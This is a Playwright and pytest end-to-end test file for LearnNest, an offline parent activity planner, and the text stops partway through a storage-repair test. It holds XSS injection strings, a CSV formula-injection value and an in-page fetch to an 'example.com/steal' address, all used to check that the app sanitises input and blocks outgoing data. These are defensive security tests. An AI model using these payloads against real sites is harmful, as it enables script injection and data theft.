"""End-to-end tests for LearnNest (Playwright + pytest).

Run:  python3 -m pytest tests -q
The app is tested exactly as a parent uses it: index.html opened from disk (file://).
"""
from __future__ import annotations

import csv
import hashlib
import io
import json
import re
import subprocess
import sys

import pytest

from conftest import (ACTIVITIES, BY_ID, CHART_URL, CHILD_ID, LAST_WEEK, NEXT_WEEK, ROOT, STORAGE_KEY, THIS_WEEK,
                      URL, VENDOR_CHART, child, item, make_state, read_block, week)

ROUTES = ["home", "week", "activities", "activity/SOC-01", "progress", "settings", "help", "about", "how", "report"]
SUBJECTS = ["social", "math", "science", "deen", "urdu", "english", "motor", "cognitive", "creativity", "life", "digital"]
URDU = re.compile(r"[؀-ۿ]")
INJECTIONS = [
    '<img src=x onerror="window.__pwned=1">',
    '"><svg onload=window.__pwned=1>',
    "<script>window.__pwned=1</script>",
    "javascript:window.__pwned=1",
    "'; window.__pwned=1; '",
    "${window.__pwned=1}",
    "‮evil\u0000name",
]


def ids(band, subject=None, screen=None):
    return [a["id"] for a in ACTIVITIES if a["ageBand"] == band and (subject is None or a["subject"] == subject)
            and (screen is None or a["screen"] == screen)]


def no_injection(page):
    assert page.evaluate("window.__pwned") is None
    assert page.evaluate("document.querySelectorAll('[onerror],[onload],main img,main script,#modal-root img').length") == 0


# ---------------------------------------------------------------- 1. data and build output
def test_activity_library_meets_the_spec():
    assert len(ACTIVITIES) >= 120
    count = {s: sum(a["subject"] == s for a in ACTIVITIES) for s in SUBJECTS}
    assert all(n >= 10 for n in count.values()), count
    assert count["social"] >= 16 and count["social"] == max(count.values())
    bands = {b: sum(a["ageBand"] == b for a in ACTIVITIES) for b in ("3-5", "6-8", "9-12", "13-15")}
    assert max(bands.values()) - min(bands.values()) <= 3, bands
    assert all(a["ageBand"] in ("9-12", "13-15") for a in ACTIVITIES if a["subject"] == "digital")
    assert len({a["id"] for a in ACTIVITIES}) == len(ACTIVITIES)
    for a in ACTIVITIES:
        assert 6 <= len(a["steps"]) <= 10 and 2 <= len(a["prepare"]) <= 4, a["id"]
        assert 3 <= len(a["parentScript"]) <= 5 and 2 <= len(a["talkAbout"]) <= 3, a["id"]
        assert a["materials"] and all(m["item"] and m["sub"] for m in a["materials"]), a["id"]
        for key in ("title", "titleUr", "whyItMatters", "learningGoal", "learningGoalUr", "easier", "harder", "safety", "successSigns"):
            assert a[key].strip(), (a["id"], key)
        assert URDU.search(a["titleUr"]) and URDU.search(a["learningGoalUr"]), a["id"]
        assert "<" not in json.dumps(a, ensure_ascii=False) and ">" not in json.dumps(a, ensure_ascii=False)


def test_activities_csv_opens_in_excel():
    raw = (ROOT / "activities.csv").read_bytes()
    assert raw.startswith(b"\xef\xbb\xbf"), "UTF-8 BOM so Excel shows Urdu correctly"
    rows = list(csv.DictReader(io.StringIO(raw.decode("utf-8-sig"))))
    assert len(rows) == len(ACTIVITIES)
    assert {"id", "title", "title_urdu", "subject", "age_band", "duration_min", "steps"} <= set(rows[0])
    assert not any(v.startswith(("=", "+", "@")) for r in rows for v in r.values() if v)


def test_build_check_passes():
    r = subprocess.run([sys.executable, str(ROOT / "build.py"), "--check"], capture_output=True, text=True)
    assert r.returncode == 0, r.stdout + r.stderr
    assert "All activity checks passed" in r.stdout


def test_analyze_survey_removes_identities(tmp_path):
    r = subprocess.run([sys.executable, str(ROOT / "analyze_survey.py"), str(ROOT / "data" / "sample_survey_responses.csv"),
                        "--feedback", str(ROOT / "data" / "sample_feedback.csv"), "--out", str(tmp_path)],
                       capture_output=True, text=True)
    assert r.returncode == 0, r.stderr
    data = json.loads((tmp_path / "survey_for_app.json").read_text(encoding="utf-8"))
    assert data["placeholder"] is True and data["respondents"] == 38
    assert {c["id"] for c in data["charts"]} >= {"challenge", "social", "subjects", "planning_time", "fb_rating"}
    for f in ("survey_for_app.json", "survey_summary.md"):
        text = (tmp_path / f).read_text(encoding="utf-8")
        assert "Sample Parent" not in text and "example.invalid" not in text and "sample comment" not in text


# ---------------------------------------------------------------- 2. security basics
def test_csp_blocks_outgoing_data(app):
    app.open()
    csp = app.page.get_attribute('meta[http-equiv="Content-Security-Policy"]', "content")
    for part in ("default-src 'none'", "connect-src 'none'", "form-action 'none'", "base-uri 'none'", "img-src data:", "object-src 'none'"):
        assert part in csp
    assert "unsafe-inline" not in csp and "unsafe-eval" not in csp
    app.allowed_errors.append("Content Security Policy")
    blocked = app.page.evaluate("""async () => {
        const v = [];
        document.addEventListener('securitypolicyviolation', e => v.push(e.violatedDirective));
        let fetchFailed = false;
        try { await fetch('https://example.com/steal?x=1'); } catch (e) { fetchFailed = true; }
        const img = new Image(); img.src = 'https://example.com/pixel.png';
        await new Promise(r => setTimeout(r, 300));
        return { fetchFailed, v };
    }""")
    assert blocked["fetchFailed"]
    assert any(d.startswith("connect-src") for d in blocked["v"]) and any(d.startswith("img-src") for d in blocked["v"])
    assert app.external == []                     # nothing left the browser ...
    assert app.csp_blocked == ["https://example.com/pixel.png"]   # ... the image was stopped by the CSP


def test_sha256_matches_python(app):
    app.open()
    for text in ["abc", "", "x" * 200, "a1b2c3:1234", "اردو 🧺"]:
        assert app.page.evaluate("t => sha256Hex(t)", text) == hashlib.sha256(text.encode()).hexdigest()
    assert app.page.evaluate("sha256Hex('abc')") == "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad"


def test_no_external_requests_on_main_screens(app):
    app.onboard()
    for r in ROUTES[:-1]:                # everything except the Project Report
        app.go(r)
    app.page.wait_for_timeout(200)
    assert app.external == []


# ---------------------------------------------------------------- 3. welcome
def test_welcome_flow_and_validation(app):
    p = app.open().page
    assert "Welcome" in app.h1() and p.is_hidden(".tabs")
    p.click("#wNext")                                            # empty name
    assert "nickname" in p.text_content(".welcome .error")
    p.fill("#wName", "<>")                                       # only forbidden symbols
    p.click("#wNext")
    assert "nickname" in p.text_content(".welcome .error")
    p.fill("#wName", "  Zara<b>  ")
    p.click("#wNext")
    assert "symbols" in app.toast_text()
    p.click("#wNext")                                            # no age chosen
    assert p.text_content(".welcome .error").strip()
    p.click('[data-action="w-age"][data-age="4"]')
    assert "3-5" in p.text_content("#bandShow")
    p.click('[data-action="w-age"][data-age="10"]')
    assert "9-12" in p.text_content("#bandShow")
    p.click('[data-action="w-age"][data-age="7"]')
    assert "6-8" in p.text_content("#bandShow")
    p.click("#wNext")
    assert p.locator('[data-action="w-interest"][data-subject="digital"]').count() == 0   # Digital is 9+
    p.click('[data-action="w-interest"][data-subject="science"]')
    p.click('[data-action="w-interest"][data-subject="creativity"]')
    p.click('[data-action="w-interest"][data-subject="creativity"]')                      # untick
    p.click("#wFinish")
    assert "Zarab" in app.h1()
    s = app.state()
    c = s["children"][0]
    assert (c["name"], c["age"], c["interests"]) == ("Zarab", 7, ["science"])
    assert set(c) == {"id", "name", "age", "interests", "done", "streak", "bestStreak", "lastDay", "levelSeen", "badges"}
    p.reload()
    assert "Zarab" in app.h1()                                  # welcome is shown only once


def test_add_second_child_and_switch(app):
    p = app.onboard("Ali", 7).page
    p.click("#childBtn")
    p.click('#modal-root [data-action="add-child"]')
    assert "Add" in app.h1()
    p.fill("#wName", "Sara")
    p.click("#wNext")
    p.click('[data-action="w-age"][data-age="11"]')
    p.click("#wNext")
    assert p.locator('[data-action="w-interest"][data-subject="digital"]').count() == 1
    p.click("#wFinish")
    assert "Sara" in app.h1() and p.text_content("#childName") == "Sara"
    p.click("#childBtn")
    p.click('#modal-root [data-action="pick-child"]:has-text("Ali")')
    assert "Ali" in app.h1()
    assert len(app.state()["children"]) == 2


# ---------------------------------------------------------------- 4. quick plan
@pytest.mark.parametrize("age,interests", [(4, []), (7, ["science"]), (10, ["digital"]), (14, [])])
def test_quick_plan_is_balanced(app, age, interests):
    app.onboard("Kid", age, interests)
    results = app.page.evaluate("""() => {
      const out = [];
      for (let n = 0; n < 25; n++) {
        const w = quickPlan(weekKeyFor(0));
        const days = {};
        for (const d of DAYS) days[d] = w[d].map(it => { const a = getActivity(it.a); return [a.id, a.subject, a.ageBand, a.duration, a.screen]; });
        out.push(days);
      }
      return out;
    }""")
    band = "3-5" if age <= 5 else "6-8" if age <= 8 else "9-12" if age <= 12 else "13-15"
    cap = 90 if band == "3-5" else 180
    for days in results:
        flat = [a for d in days.values() for a in d]
        subjects = {a[1] for a in flat}
        assert {"social", "deen", "math"} <= subjects
        assert subjects & {"urdu", "english"} and subjects & {"motor", "cognitive"}
        assert all(a[2] == band for a in flat)
        assert len({a[0] for a in flat}) == len(flat), "no activity twice"
        assert sum(a[4] for a in flat) <= (1 if "digital" in interests else 0)
        for d, acts in days.items():
            assert acts, f"{d} is empty"
            assert len({a[1] for a in acts}) == len(acts), "same subject twice on one day"
            assert sum(a[3] for a in acts) <= cap
        assert len(days["sun"]) == 1 and days["sun"][0][1] in ("social", "life", "creativity")


def test_make_my_week_button_and_replace_confirm(app):
    p = app.onboard().page
    p.click('[data-action="quickplan-home"]')
    assert "ready" in app.toast_text()
    assert p.locator(".today-list .act-card").count() >= 2
    app.go("week")
    first = app.state()["plans"][CHILD_ID if False else app.state()["activeChild"]][THIS_WEEK]
    p.click('[data-action="quickplan"]')
    assert p.is_visible('[data-action="confirm-yes"]')
    p.click('#modal-root [data-action="close-modal"]')            # "No, go back" keeps the plan
    assert app.state()["plans"][app.state()["activeChild"]][THIS_WEEK] == first
    p.click('[data-action="quickplan"]')
    app.confirm()
    assert app.state()["plans"][app.state()["activeChild"]][THIS_WEEK] != first


# ---------------------------------------------------------------- 5. planning actions
def test_add_remove_undo_move(app):
    p = app.seed(make_state()).page
    app.go("activities")
    card = p.locator(".grid-cards .act-card").first
    title = card.locator(".act-title").text_content()
    card.locator('[data-action="quick-add"]').click()
    p.click('[data-action="pk-day"][data-day="wed"]')
    assert "Wednesday" in app.toast_text()
    plan = app.state()["plans"][CHILD_ID][THIS_WEEK]
    assert len(plan["wed"]) == 1
    # Add to a NEXT week from the detail page
    p.click(".grid-cards .act-card >> nth=1 >> .act-link")
    p.click('[data-action="add-to-plan"]')
    p.click('[data-action="pk-week"][data-n="1"]')
    p.click('[data-action="pk-day"][data-day="sat"]')
    assert len(app.state()["plans"][CHILD_ID][NEXT_WEEK]["sat"]) == 1
    # Add from a day's "Add activity" picker, with subject chip and search
    app.go("week")
    p.click('.day[data-drop-day="mon"] [data-action="open-add"]')
    p.click('[data-action="pk-subject"][data-subject="deen"]')
    assert p.locator("#pkList [data-action=pk-add]").count() == len(ids("6-8", "deen"))
    p.fill("#pkQ", "zzzz-nothing")
    assert p.locator("#pkList [data-action=pk-add]").count() == 0
    p.fill("#pkQ", "")
    p.click("#pkList [data-action=pk-add] >> nth=0")
    assert BY_ID[app.state()["plans"][CHILD_ID][THIS_WEEK]["mon"][0]["a"]]["subject"] == "deen"
    # Remove + Undo (same place)
    p.click('[data-action="pick-day"][data-idx="2"]') if p.is_visible(".day-chips") else None
    p.click('.day[data-drop-day="wed"] [data-action="remove-item"]')
    assert "Removed" in app.toast_text() and title in app.toast_text()
    assert app.state()["plans"][CHILD_ID][THIS_WEEK]["wed"] == []
    p.click('#toast-root [data-action="undo"]')
    assert len(app.state()["plans"][CHILD_ID][THIS_WEEK]["wed"]) == 1
    # Undo disappears after 5 seconds
    p.click('.day[data-drop-day="wed"] [data-action="remove-item"]')
    p.wait_for_timeout(5300)
    assert p.locator('#toast-root [data-action="undo"]').count() == 0
    assert p.evaluate("ui.undo") is None
    # Move with the Move menu (same day is disabled)
    p.click('.day[data-drop-day="mon"] [data-action="move-item"]')
    assert p.is_disabled('[data-action="pk-day"][data-day="mon"]')
    p.click('[data-action="pk-day"][data-day="fri"]')
    plan = app.state()["plans"][CHILD_ID][THIS_WEEK]
    assert plan["mon"] == [] and len(plan["fri"]) == 1 and "Friday" in app.toast_text()


def test_drag_and_drop_on_laptop(app):
    app.seed(make_state(plans={CHILD_ID: {THIS_WEEK: week(mon=["MAT-04"])}}), "week")
    p = app.page
    assert p.locator(".day:visible").count() == 7
    p.drag_and_drop('.day[data-drop-day="mon"] .plan-item', '.day[data-drop-day="thu"]')
    plan = app.state()["plans"][CHILD_ID][THIS_WEEK]
    assert plan["mon"] == [] and plan["thu"][0]["a"] == "MAT-04"


def test_hide_and_restore(app):
    p = app.seed(make_state(), "activity/SOC-05").page
    title = app.h1()
    p.click('[data-action="hide-activity"]')
    assert "Activities" in app.h1() and "hidden" in app.toast_text().lower()
    assert title not in p.text_content("#results")
    assert app.state()["hidden"] == ["SOC-05"]
    app.go("settings")
    assert title in p.text_content("#hiddenSec")
    p.click('#hiddenSec [data-action="restore-hidden"]')
    assert app.state()["hidden"] == []
    app.go("activities")
    assert title in p.text_content("#results")


def test_custom_activity_create_edit_delete(app):
    p = app.seed(make_state()).page
    app.go("activities")
    p.click('main [data-action="create-custom"]')
    form = "#modal-root form"
    p.click(f"{form} button[type=submit]")
    assert "name" in p.text_content("#customErr").lower()
    p.fill(f"{form} [name=title]", INJECTIONS[0] + "Bake roti")
    p.fill(f"{form} [name=minutes]", "999")
    p.click(f"{form} button[type=submit]")
    assert p.text_content("#customErr").strip()
    p.fill(f"{form} [name=minutes]", "25")
    p.click(f"{form} button[type=submit]")
    assert "step" in p.text_content("#customErr").lower()
    p.select_option(f"{form} [name=subject]", "life")
    p.select_option(f"{form} [name=band]", "6-8")
    p.fill(f"{form} [name=materials]", "flour\nwater\n" + INJECTIONS[1])
    p.fill(f"{form} [name=steps]", "1. Wash hands\n2. Mix flour and water\n- Roll the dough\n" + INJECTIONS[2])
    p.click(f"{form} button[type=submit]")
    s = app.state()
    assert len(s["custom"]) == 1
    c = s["custom"][0]
    assert "<" not in json.dumps(c) and ">" not in json.dumps(c)
    assert c["steps"][:3] == ["Wash hands", "Mix flour and water", "Roll the dough"]
    assert c["duration"] == 25 and c["subject"] == "life"
    assert "Bake roti" in app.h1()
    no_injection(p)
    # Add it to the plan, then edit and delete it
    p.click('[data-action="add-to-plan"]')
    p.click('[data-action="pk-day"][data-day="tue"]')
    p.click('main [data-action="edit-custom"]')
    p.fill(f"{form} [name=title]", "Make roti together")
    p.click(f"{form} button[type=submit]")
    assert app.h1() == "Make roti together"
    app.go("activities")
    p.fill("#q", "roti together")
    assert p.locator("#results .act-card").count() == 1
    app.go("activity/" + c["id"])
    p.click('main [data-action="delete-custom"]')
    app.confirm()
    s = app.state()
    assert s["custom"] == [] and s["plans"][CHILD_ID][THIS_WEEK]["tue"] == []


def test_copy_and_clear_week(app):
    plans = {CHILD_ID: {LAST_WEEK: week(mon=["MAT-04", "SOC-05"], sun=["LIF-05"])}}
    p = app.seed(make_state(plans=plans), "week").page
    p.click('[data-action="copy-week"]')
    app.confirm()
    assert "copied" in app.toast_text()
    copied = app.state()["plans"][CHILD_ID][THIS_WEEK]
    assert [i["a"] for i in copied["mon"]] == ["MAT-04", "SOC-05"] and [i["a"] for i in copied["sun"]] == ["LIF-05"]
    assert not any(i["d"] for d in copied.values() for i in d)
    p.click('[data-action="clear-week"]')
    p.click('#modal-root [data-action="close-modal"]')             # cancel keeps it
    assert THIS_WEEK in app.state()["plans"][CHILD_ID]
    p.click('[data-action="clear-week"]')
    app.confirm()
    assert THIS_WEEK not in app.state()["plans"][CHILD_ID]
    p.click('[data-action="week-step"][data-n="1"]')
    p.click('[data-action="copy-week"]')                         # the week before (this week) is now empty
    assert "no activities" in app.toast_text()


# ---------------------------------------------------------------- 6. activities and filters
def expected(lib, subjects=(), bands=(), times=(), screens=(), q=""):
    groups = {"t15": (0, 15), "t30": (16, 30), "t60": (31, 60), "t61": (61, 10**6)}
    out = []
    for a in lib:
        if subjects and a["subject"] not in subjects: continue
        if bands and a["ageBand"] not in bands: continue
        if times and not any(groups[t][0] <= a["duration"] <= groups[t][1] for t in times): continue
        if screens and ("yes" if a["screen"] else "no") not in screens: continue
        if q and q.lower() not in a["_search"]: continue
        out.append(a["id"])
    return out


def test_filters_or_inside_and_between_groups(app):
    p = app.seed(make_state(), "activities").page
    lib = p.evaluate("""() => allActivities().map(a => ({id: a.id, subject: a.subject, ageBand: a.ageBand, duration: a.duration,
        screen: a.screen, _search: searchTextOf(a)}))""")
    count = lambda: int(re.search(r"\d+", p.text_content(".results-count")).group())
    shown = lambda: sorted(p.eval_on_selector_all("#results .act-link", "els => els.map(e => e.getAttribute('href').split('/').pop())"))
    assert count() == len(expected(lib, bands=["6-8"]))                       # default: the child's age band
    p.click('[data-action="subject"][data-subject="math"]')
    p.click('[data-action="subject"][data-subject="science"]')
    assert shown() == sorted(expected(lib, ["math", "science"], ["6-8"]))     # OR inside subjects
    p.click("#filterBtn")
    p.click('#filterPanel [data-action="f-band"][data-v="9-12"]')
    assert shown() == sorted(expected(lib, ["math", "science"], ["6-8", "9-12"]))
    p.click('#filterPanel [data-action="f-time"][data-v="t30"]')
    p.click('#filterPanel [data-action="f-time"][data-v="t15"]')
    exp = sorted(expected(lib, ["math", "science"], ["6-8", "9-12"], ["t15", "t30"]))
    assert shown() == exp and count() == len(exp)                            # AND between groups
    p.click('#activeFilters [data-action="f-band"][data-v="6-8"]')            # remove a chip
    assert shown() == sorted(expected(lib, ["math", "science"], ["9-12"], ["t15", "t30"]))
    p.click('[data-action="clear-filters"]')
    assert count() == len(lib)
    p.click('#filterPanel [data-action="f-screen"][data-v="yes"]')
    assert shown() == sorted(expected(lib, screens=["yes"]))
    p.click('[data-action="clear-filters"]')
    p.fill("#q", "rupee")
    assert shown() == sorted(expected(lib, q="rupee")) and shown()
    p.fill("#q", "ریاضی")                                                     # Urdu search works too
    assert shown() == sorted(expected(lib, q="ریاضی")) and shown()
    p.fill("#q", "qqqqzz")
    assert count() == 0 and p.is_visible("#results .empty")


def test_activity_detail_contents(app):
    p = app.seed(make_state(), "activity/DEE-01").page
    a = BY_ID["DEE-01"]
    assert app.h1() == a["title"]
    assert p.is_visible("[data-verify]") and "verify" in p.text_content("[data-verify]").lower()
    assert p.locator(".steps-list li").count() == len(a["steps"])
    for m in a["materials"]:
        assert m["sub"] in p.text_content("main")
    for label in ["Why it matters", "What you need", "Before you start", "Safety", "Steps", "Things you can say",
                  "Talk about it afterwards", "Make it easier", "Make it harder", "Signs it worked"]:
        assert label in p.text_content("main"), label
    app.go("activity/MAT-01")
    assert p.locator("[data-verify]").count() == 0
    app.go("activity/NOPE-99")
    assert "not found" in app.h1().lower()


# ---------------------------------------------------------------- 7. levels, streaks, feedback
def level_state(done=9, **kw):
    plans = {CHILD_ID: {THIS_WEEK: week(mon=["MAT-04", "SOC-05", "SCI-04"])}}
    return make_state(children=[child(done=done, levelSeen=1 + done // 10, **kw)], plans=plans)


def test_level_up_celebration_and_feedback_card(app):
    p = app.seed(level_state(9, lastDay="2026-12-06", streak=2, bestStreak=2)).page
    assert "9 of 10" in p.text_content(".level-card")
    p.click('.today-list [data-action="done"] >> nth=0')
    assert p.is_visible(".celebrate") and "Level 2" in p.text_content(".celebrate")
    c = app.state()["children"][0]
    assert c["done"] == 10 and "lvl2" in c["badges"] and c["streak"] == 3 and "streak3" in c["badges"]
    p.click('.celebrate [data-action="close-modal"]')
    assert "How is LearnNest" in p.text_content("#modal-root") or p.is_visible('[data-action="fb-save"]')
    p.keyboard.press("Escape")                                    # not closed by accident
    assert p.is_visible('[data-action="fb-save"]')
    p.click('[data-action="fb-save"]')
    assert p.text_content("#fbErr").strip()
    p.click('[data-action="fb-star"][data-v="4"]')
    p.click('[data-action="fb-choose"][data-q="ease"][data-v="okay"]')
    p.click('[data-action="fb-choose"][data-q="clarity"][data-v="mostly"]')
    p.click('[data-action="fb-choose"][data-q="again"][data-v="yes"]')
    p.fill("#fbComment", "<script>window.__pwned=1</script>Very helpful")
    p.click('[data-action="fb-save"]')
    assert "Thank" in app.toast_text()
    s = app.state()
    assert s["feedbackAsked"] is True
    fb = s["feedback"][0]
    assert set(fb) == {"date", "rating", "ease", "clarity", "again", "comment"}
    assert (fb["rating"], fb["ease"], fb["clarity"], fb["again"], fb["date"]) == (4, "okay", "mostly", "yes", THIS_WEEK)
    assert "<" not in fb["comment"] and "Very helpful" in fb["comment"] and "Ali" not in json.dumps(fb)
    no_injection(p)
    # Level 3 later: celebration again, but no second feedback card
    p.evaluate("""() => { const c = currentChild(); c.done = 19; c.levelSeen = 2; saveState(); render(); }""")
    p.click('.today-list [data-action="done"] >> nth=0')
    assert "Level 3" in p.text_content(".celebrate")
    p.click('.celebrate [data-action="close-modal"]')
    assert p.locator("#modal-root .modal").count() == 0
    assert len(app.state()["feedback"]) == 1


def test_feedback_card_can_be_skipped(app):
    p = app.seed(level_state(9)).page
    p.click('.today-list [data-action="done"] >> nth=0')
    p.click('.celebrate [data-action="close-modal"]')
    p.click('[data-action="fb-skip"]')
    s = app.state()
    assert s["feedbackAsked"] is True and s["feedback"] == []
    assert p.locator("#modal-root .modal").count() == 0


def test_done_and_not_done_update_level_bar(app):
    p = app.seed(level_state(3)).page
    p.click('.today-list [data-action="done"] >> nth=0')
    assert "Well done" in app.toast_text() and "4 of 10" in p.text_content(".level-card")
    p.click('.today-list [data-action="undone"]')
    assert "3 of 10" in p.text_content(".level-card")
    assert app.state()["children"][0]["done"] == 3


def test_feedback_csv_export(app):
    fb = [{"date": "2026-12-05", "rating": 5, "ease": "very_easy", "clarity": "yes", "again": "yes", "comment": "=HYPERLINK(\"x\") great"},
          {"date": "2026-12-06", "rating": 2, "ease": "hard", "clarity": "no", "again": "maybe", "comment": "بہت اچھا, \"quoted\""}]
    p = app.seed(make_state(feedback=fb, feedbackAsked=True), "settings").page
    with p.expect_download() as d:
        p.click('[data-action="export-feedback"]')
    dl = d.value
    assert re.fullmatch(r"learnnest_feedback_2026-12-07\.csv", dl.suggested_filename)
    raw = open(dl.path(), "rb").read()
    assert raw.startswith(b"\xef\xbb\xbf")
    rows = list(csv.reader(io.StringIO(raw.decode("utf-8-sig"))))
    assert rows[0] == ["response_id", "date", "app_rating", "easy_to_use", "instructions_clear", "use_again", "comment"]
    assert rows[1][:6] == ["1", "2026-12-05", "5", "very_easy", "yes", "yes"] and rows[1][6].startswith("'=")
    assert rows[2][6] == 'بہت اچھا, "quoted"'
    assert "Ali" not in raw.decode("utf-8-sig")


def test_no_statistics_in_main_tabs(app):
    fb = [{"date": "2026-12-05", "rating": 5, "ease": "very_easy", "clarity": "yes", "again": "yes", "comment": "nice"}]
    p = app.seed(make_state(feedback=fb, feedbackAsked=True)).page
    for r in ["home", "week", "activities", "progress"]:
        app.go(r)
        text = p.text_content("main").lower()
        assert "survey" not in text and "feedback" not in text and "respondent" not in text and "rating" not in text, r
        assert p.locator("main .chart-card").count() == 0


# ---------------------------------------------------------------- 8. progress and suggestions
def sugs(app):
    return app.page.evaluate("suggestions(currentChild(), weekKeyFor(0)).map(s => s.id)")


def test_suggestion_rules(app):
    p = app.seed(make_state()).page
    assert sugs(app) == ["empty"]
    assert p.locator("main .tip-card").count() == 1 and "plan" in p.text_content("main .tip-card")
    # Only maths on weekdays: no social, no motor, Sunday empty
    plans = {CHILD_ID: {THIS_WEEK: week(**{d: ["MAT-04"] for d in ("mon", "tue", "wed", "thu", "fri")})}}
    app.seed(make_state(plans=plans), "progress")
    assert sugs(app)[:2] == ["social", "motor"] and "sunday" in sugs(app)
    assert p.locator("main .tip-card").count() == 2
    assert "not AI" in p.text_content(".rules-note")
    app.go("home")
    assert p.locator("main .tip-card").count() == 1
    # Screen time over 30 % (age 10)
    plans = {CHILD_ID: {THIS_WEEK: week(mon=["DIG-07", "SOC-09"], tue=["DIG-08"], sun=["LIF-07"])}}
    app.seed(make_state(children=[child(age=10)], plans=plans))
    assert "screen" in sugs(app)
    # Overloaded day + empty weekdays + core subject missing two weeks
    over = ids("6-8", "social")[:2] + ["CRE-11", "SOC-15"]
    plans = {CHILD_ID: {THIS_WEEK: week(mon=over, sun=["LIF-05"]), LAST_WEEK: week(mon=["SOC-05"])}}
    app.seed(make_state(plans=plans))
    s = sugs(app)
    assert {"overload", "emptydays", "core"} <= set(s)
    assert "motor" in s                                         # age 7: motor rule applies
    app.seed(make_state(children=[child(age=14)], plans=plans))
    assert "motor" not in sugs(app)                             # motor rule only up to age 12
    # Suggestion button opens the add picker filtered by subject
    app.seed(make_state(plans={CHILD_ID: {THIS_WEEK: week(mon=["MAT-04"], sun=["LIF-05"])}}), "progress")
    p.click('main .tip-card [data-subject="social"]')
    assert p.get_attribute('[data-action="pk-subject"][data-subject="social"]', "aria-pressed") == "true"


def test_progress_ring_and_balance(app):
    plans = {CHILD_ID: {THIS_WEEK: week(mon=["MAT-04", "SOC-05"], tue=["SCI-04", "SOC-06"])}}
    plans[CHILD_ID][THIS_WEEK]["mon"][0]["d"] = True
    p = app.seed(make_state(plans=plans), "progress").page
    assert "25%" in p.text_content(".ring-wrap") and "1 of 4" in p.text_content(".ring-wrap")
    social = p.locator(".balance-row.subj-social .num").text_content()
    assert social == "2"
    assert p.locator(".balance-row.subj-digital").count() == 0         # age 7: no Digital row
    widths = p.eval_on_selector_all(".balance-row .bar-fill", "els => els.map(e => e.style.width)")
    assert "100%" in widths


# ---------------------------------------------------------------- 9. language
def test_urdu_and_rtl_on_every_page(make_app):
    app = make_app(width=375, height=740)
    p = app.seed(make_state(plans={CHILD_ID: {THIS_WEEK: week(mon=["MAT-04", "SOC-05"])}})).page
    p.click("#langBtn")
    assert app.state()["lang"] == "ur"
    for r in ROUTES:
        app.go(r)
        assert p.get_attribute("html", "dir") == "rtl" and p.get_attribute("html", "lang") == "ur", r
        assert URDU.search(app.h1()), (r, app.h1())
        assert p.evaluate("document.documentElement.scrollWidth") <= 375, r
        english = p.evaluate("""() => [...document.querySelectorAll('main button, main a, main h1, main h2, main label, main summary, .tabs a, header button')]
            .filter(e => e.offsetParent && !e.closest('[lang=en], #chartGrid, .code, table, [dir=ltr]'))
            .map(e => e.textContent.trim()).filter(t => /[A-Za-z]{3,}/.test(t) && !/[\\u0600-\\u06FF]/.test(t))""")
        english = [e for e in english if e not in ("English",) and "Ali" not in e]   # the nickname is data, not a label
        assert english == [], (r, english)
    for tab in p.locator(".tab-label").all_text_contents():
        assert URDU.search(tab)
    app.go("activities")
    titles = p.locator("#results .act-title").all_text_contents()
    assert titles and all(URDU.search(t) for t in titles)
    app.go("activity/MAT-04")
    assert app.h1() == BY_ID["MAT-04"]["titleUr"] and BY_ID["MAT-04"]["learningGoalUr"] in p.text_content("main")
    p.reload()
    assert p.get_attribute("html", "dir") == "rtl"
    p.click("#langBtn")
    assert p.get_attribute("html", "dir") == "ltr" and app.h1() == BY_ID["MAT-04"]["title"]


def test_urdu_welcome_and_dialogs(app):
    p = app.open().page
    p.click("#langBtn")
    assert URDU.search(app.h1()) and p.get_attribute("html", "dir") == "rtl"
    app.onboard("علی", 6)
    assert "علی" in app.h1()
    p.click("#moreBtn")
    assert all(URDU.search(t) for t in p.locator("#modal-root .menu-list button").all_text_contents())


# ---------------------------------------------------------------- 10. PIN
def test_parent_pin(app):
    p = app.seed(make_state(), "settings").page
    p.click('[data-action="set-pin"]')
    p.fill("[name=pin1]", "12"); p.fill("[name=pin2]", "12")
    p.click("#modal-root button[type=submit]")
    assert "4 to 6" in p.text_content("#pinSetErr")
    p.fill("[name=pin1]", "2468"); p.fill("[name=pin2]", "2469")
    p.click("#modal-root button[type=submit]")
    assert "not the same" in p.text_content("#pinSetErr")
    p.fill("[name=pin2]", "2468")
    p.click("#modal-root button[type=submit]")
    pin = app.state()["pin"]
    assert re.fullmatch(r"[0-9a-f]{32}", pin["salt"]) and re.fullmatch(r"[0-9a-f]{64}", pin["hash"])
    assert pin["hash"] == hashlib.sha256(f"{pin['salt']}:2468".encode()).hexdigest()
    raw = p.evaluate("k => localStorage.getItem(k)", STORAGE_KEY)
    assert '"2468"' not in raw and ":2468" not in raw
    p.reload()
    assert "locked" in app.h1().lower() and p.locator('[data-action="delete-all"]').count() == 0
    p.fill("#pinInput", "1111")
    p.press("#pinInput", "Enter")
    assert "Wrong" in p.text_content("#pinErr")
    p.fill("#pinInput", "2468")
    p.press("#pinInput", "Enter")
    assert "Settings" in app.h1() and p.is_visible('[data-action="delete-all"]')
    p.click('[data-action="lock"]')
    for _ in range(5):
        p.fill("#pinInput", "0000")
        p.press("#pinInput", "Enter")
    assert "wait" in p.text_content("#pinErr").lower()
    p.fill("#pinInput", "2468")                                  # even the right PIN waits during the lock
    p.press("#pinInput", "Enter")
    assert "locked" in app.h1().lower()


# ---------------------------------------------------------------- 11. storage robustness
def test_reload_keeps_everything(app):
    p = app.onboard("Bilal", 9, ["science"]).page
    p.click('[data-action="quickplan-home"]')
    p.click('.today-list [data-action="done"] >> nth=0')
    p.click("#langBtn")
    before = app.state()
    p.reload()
    assert app.state() == before
    assert "بلال" not in app.h1() and "Bilal" in app.h1() and p.get_attribute("html", "dir") == "rtl"
    assert p.locator(".today-list .done-badge").count() == 1


def test_invalid_json_storage(app):
    p = app.seed("{not valid json!!").page
    assert "Welcome" in app.h1()
    assert "damaged" in app.toast_text()
    assert p.evaluate("localStorage.getItem('learnnest.v2.damaged')") == "{not valid json!!"
    assert app.state()["children"] == []


def test_tampered_storage_is_repaired(app):
    bad = {
        "v": 2, "lang": "xx", "activeChild": "nope",
        "children": [
            {"id": "bad", "name": INJECTIONS[0] + "Zed", "age": 99, "interests": ["math", "hack", None],
             "done": -5, "streak": "lots", "badges": ["lvl2", "fake"], "levelSeen": 1e9},
            "a string", {"name": "No age"}, None,
        ],
        "plans": {"bad": {THIS_WEEK: {"mon": [{"u": "x", "a": "MAT-04", "d": "yes"}, {"a": "ZZZ-99"}, {"a": "<script>"}], "tue": "oops"},
                          "not-a-date": {"mon": []}, "2026-12-08": {"mon": [{"a": "MAT-04"}]}}},
        "hidden": ["SOC-01", "<x>", 5],
